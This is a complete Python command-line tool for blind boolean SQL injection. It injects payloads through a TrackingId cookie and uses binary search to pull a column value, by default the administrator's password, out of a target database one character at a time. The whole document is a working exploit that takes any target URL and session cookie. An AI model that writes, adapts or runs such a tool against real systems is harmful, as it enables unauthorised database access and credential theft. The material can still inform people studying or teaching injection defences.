from unittest import result
import requests
import sys
import argparse
def get_arg():
    parser=argparse.ArgumentParser(description='Blind SQL Injection Exploit Tool')
    parser.add_argument("-u","--name",dest='url',required=True,help='Target URL')
    parser.add_argument("-s","--session",dest='session',required=True,help='Session Cookie Value')
    parser.add_argument("-S","--success",dest='st',required=True,help='String that indicates TRUE RESPONSE')
    parser.add_argument("-t","--table",dest='tab',default="users",help='TABLE NAME (DEFAULT:USERS)')
    parser.add_argument("-c","--col-known",dest='known',default="username",help='Known column (Default:username)')
    parser.add_argument("-i","--input",dest='inp',default="administrator",help='Input value (Default:administrator)')
    parser.add_argument("-T","--target",dest='target',default="password",help='Target column to steal (Default: password)')
    return parser.parse_args()
def valid(query,url,session,st):
    cookies = {
        "TrackingId":query,
        "session":session
    }
    try:
        r=requests.get(url,cookies=cookies)
        return st in r.text
    except Exception as e:
        print(f"\n[!] i'm sorry, something went wrong, check inputs, and change the default inputs if was not like you want (-t.-c,-i,-T)")
def dichotomie(a,b,inp,session,tab,pos,target,known,url,st):
    while a<=b:
        middle=(b+a)//2
        query=f"x' OR EXISTS(SELECT 1 FROM {tab} WHERE {known} = '{inp}' AND ASCII(SUBSTRING({target},{pos},1)) > {middle}) -- "
        if valid(query,url,session,st):
            a=middle+1
        else:
            b=middle-1
    return a
def length(inp,tab,url,session,known,target,st):
    leng=1;
    while True:
        query=f"x' OR EXISTS(SELECT 1 FROM {tab} WHERE {known} = '{inp}' AND LENGTH({target})={leng}) -- "
        if valid(query,url,session,st):
            return leng
        else:
            leng+=1
            if leng > 500:
                print("Length check failed or > 50.")
                return 0
def getPass(args):
    url=args.url
    session=args.session
    st=args.st
    tab=args.tab
    inp=args.inp
    known=args.known
    target=args.target
    leng=length(inp,tab,url,session,known,target,st)
    if leng==0:
        return
    password=""
    print(f"[*] Here we go starting the process of extraction from table '{tab}',column '{target}' where the value of '{known}' is {inp}")
    for i in range(1,leng+1):
        password+=chr(dichotomie(32,126,inp,session,tab,i,target,known,url,st))
        sys.stdout.write(f"\r[+] Progress: {password}")
        sys.stdout.flush()
    return password
if __name__=="__main__":
    args=get_arg()
    print("\n" + "="*40)
    print(f" Target: {args.url}")
    print(f" User:   {args.inp}")
    print("="*40 + "\n")
    result=getPass(args)
    if result:
        print(f"\n\n[SUCCESS] {args.target.upper()}: {result}")
    else:
        print("\n[-] Attack failed.")